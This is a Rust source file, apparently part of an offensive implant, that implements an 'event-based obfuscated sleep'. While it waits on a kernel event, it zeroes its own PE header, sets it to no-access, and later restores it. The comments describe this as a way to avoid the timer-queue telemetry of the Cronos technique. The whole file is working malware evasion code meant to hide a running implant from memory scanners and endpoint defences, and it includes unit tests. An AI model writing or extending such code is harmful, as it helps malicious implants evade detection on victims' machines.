//! Event-based PE-header obfuscated sleep (WS-F3 transitional technique).
//!
//! Unlike Cronos, this does not create timer queues or touch `.rdata`/heap
//! memory. One blocking thread zeroes the PE header page, switches it to
//! `PAGE_NOACCESS`, waits on a kernel event for `duration_ms`, then restores
//! the header bytes and original protection before returning. This removes
//! timer-queue telemetry while staying safe under Tokio worker threads.

use std::cell::RefCell;
use std::ptr;
use std::sync::atomic::{AtomicU32, Ordering};

use thiserror::Error;
use tracing::warn;
use windows_sys::Win32::Foundation::{CloseHandle, FALSE, GetLastError, WAIT_OBJECT_0};
use windows_sys::Win32::System::Memory::{
    MEMORY_BASIC_INFORMATION, PAGE_NOACCESS, PAGE_READWRITE, VirtualProtect, VirtualQuery,
};
use windows_sys::Win32::System::Threading::{CreateEventW, WaitForSingleObject};

/// Errors returned by [`event_sleep`].
#[derive(Debug, Error)]
pub enum EventSleepError {
    /// Could not locate the current module image.
    #[error("failed to locate module image")]
    ModuleBase,
    /// The mapped PE image is malformed.
    #[error("invalid PE image")]
    InvalidImage,
    /// Kernel event creation or protection switch failed.
    #[error("Win32 call failed: {0}")]
    Win32(u32),
}

/// Maximum PE header bytes to back up (DOS + NT + section table).
const HEADER_BACKUP_LEN: usize = 0x1000;
/// Maximum wait slice in milliseconds (keeps header stomp window bounded).
const MAX_WAIT_SLICE_MS: u64 = 1000;

thread_local! {
    /// Backup buffer for the PE header page during an event-based sleep.
    static HEADER_BACKUP: RefCell<[u8; HEADER_BACKUP_LEN]> =
        const { RefCell::new([0u8; HEADER_BACKUP_LEN]) };
}

/// Current in-flight sleep operation; serialises concurrent sleep requests.
static ACTIVE: AtomicU32 = AtomicU32::new(0);

/// Perform one event-based obfuscated sleep of `duration_ms`.
pub fn event_sleep(duration_ms: u64) -> Result<(), EventSleepError> {
    if duration_ms == 0 {
        return Ok(());
    }
    if ACTIVE.swap(1, Ordering::AcqRel) != 0 {
        ACTIVE.store(0, Ordering::Release);
        std::thread::sleep(std::time::Duration::from_millis(duration_ms));
        return Ok(());
    }
    let result = event_sleep_inner(duration_ms);
    ACTIVE.store(0, Ordering::Release);
    result
}

/// RAII guard restoring the PE header even if a wait/protect fails.
struct HeaderGuard {
    base: *mut u8,
    len: usize,
    old_protect: u32,
    restored: bool,
}

impl Drop for HeaderGuard {
    fn drop(&mut self) {
        if self.restored {
            return;
        }
        // SAFETY: base/len/old_protect were captured from a successful VirtualProtect.
        unsafe {
            let mut dummy = 0u32;
            if VirtualProtect(self.base.cast(), self.len, PAGE_READWRITE, &mut dummy) != FALSE {
                HEADER_BACKUP.with(|cell| {
                    ptr::copy_nonoverlapping(cell.borrow().as_ptr(), self.base, self.len);
                });
                VirtualProtect(self.base.cast(), self.len, self.old_protect, &mut dummy);
            }
        }
    }
}

fn event_sleep_inner(duration_ms: u64) -> Result<(), EventSleepError> {
    // SAFETY: GetModuleHandleW(NULL) returns the current process image base.
    let base = crate::dynapi::get_module_handle_w(ptr::null()) as *mut u8;
    if base.is_null() {
        return Err(EventSleepError::ModuleBase);
    }
    // SAFETY: base points to the mapped PE image for the process lifetime.
    let (image_size, region_size) = unsafe {
        if *(base as *const u16) != 0x5A4D {
            return Err(EventSleepError::InvalidImage);
        }
        let e_lfanew = *(base.add(0x3C) as *const u32) as usize;
        let nt = base.add(e_lfanew);
        if *(nt as *const u32) != 0x0000_4550 {
            return Err(EventSleepError::InvalidImage);
        }
        let image_size = *(nt.add(0x50) as *const u32) as usize;
        let mut info: MEMORY_BASIC_INFORMATION = std::mem::zeroed();
        if VirtualQuery(base.cast(), &mut info, std::mem::size_of::<MEMORY_BASIC_INFORMATION>())
            == 0
        {
            return Err(EventSleepError::Win32(GetLastError()));
        }
        (image_size, info.RegionSize)
    };
    if image_size == 0 || region_size < HEADER_BACKUP_LEN {
        return Err(EventSleepError::InvalidImage);
    }
    let header_len = HEADER_BACKUP_LEN.min(region_size);

    // SAFETY: CreateEventW with null attributes/literal name is valid.
    let event = unsafe { CreateEventW(ptr::null(), FALSE, FALSE, ptr::null()) };
    if event.is_null() {
        return Err(EventSleepError::Win32(unsafe { GetLastError() }));
    }

    // SAFETY: header_len <= region_size; backup buffer has HEADER_BACKUP_LEN bytes.
    HEADER_BACKUP.with(|cell| unsafe {
        ptr::copy_nonoverlapping(base, cell.borrow_mut().as_mut_ptr(), header_len);
    });
    let mut old_protect: u32 = 0;
    // SAFETY: base/header_len cover the committed PE header page.
    if unsafe { VirtualProtect(base.cast(), header_len, PAGE_READWRITE, &mut old_protect) } == FALSE
    {
        // SAFETY: event handle is owned by this function.
        unsafe { CloseHandle(event) };
        return Err(EventSleepError::Win32(unsafe { GetLastError() }));
    }
    let mut guard = HeaderGuard { base, len: header_len, old_protect, restored: false };
    // SAFETY: the backup was taken before zeroing; header_len is within the page.
    unsafe {
        ptr::write_bytes(base, 0, header_len);
        let mut dummy = 0u32;
        VirtualProtect(base.cast(), header_len, PAGE_NOACCESS, &mut dummy);
    }

    // Wait in bounded slices so the NOACCESS window never spans an unbounded
    // period and the guard can restore promptly.
    let mut remaining = duration_ms;
    while remaining > 0 {
        let slice = remaining.min(MAX_WAIT_SLICE_MS);
        // SAFETY: event is a valid Win32 event handle.
        let status = unsafe { WaitForSingleObject(event, slice as u32) };
        if status == WAIT_OBJECT_0 {
            break;
        }
        remaining = remaining.saturating_sub(slice);
    }

    // Restore header bytes and original protection.
    // SAFETY: base/len/old_protect were captured above; backup is valid.
    unsafe {
        let mut dummy = 0u32;
        let ok = VirtualProtect(base.cast(), header_len, PAGE_READWRITE, &mut dummy);
        if ok != FALSE {
            HEADER_BACKUP.with(|cell| {
                ptr::copy_nonoverlapping(cell.borrow().as_ptr(), base, header_len);
            });
            VirtualProtect(base.cast(), header_len, old_protect, &mut dummy);
            guard.restored = true;
        } else {
            warn!(error = GetLastError(), "event sleep: header restore failed");
        }
    }
    // SAFETY: event handle is owned by this function.
    unsafe { CloseHandle(event) };
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn zero_duration_is_noop() {
        assert!(event_sleep(0).is_ok());
    }

    #[test]
    fn short_event_sleep_restores_pe_header() {
        let base = crate::dynapi::get_module_handle_w(ptr::null()) as *const u8;
        let before = unsafe { [*base, *base.add(1)] };
        assert_eq!(before, [b'M', b'Z']);
        assert!(event_sleep(40).is_ok());
        let after = unsafe { [*base, *base.add(1)] };
        assert_eq!(after, before, "PE MZ magic must be restored");
    }
}
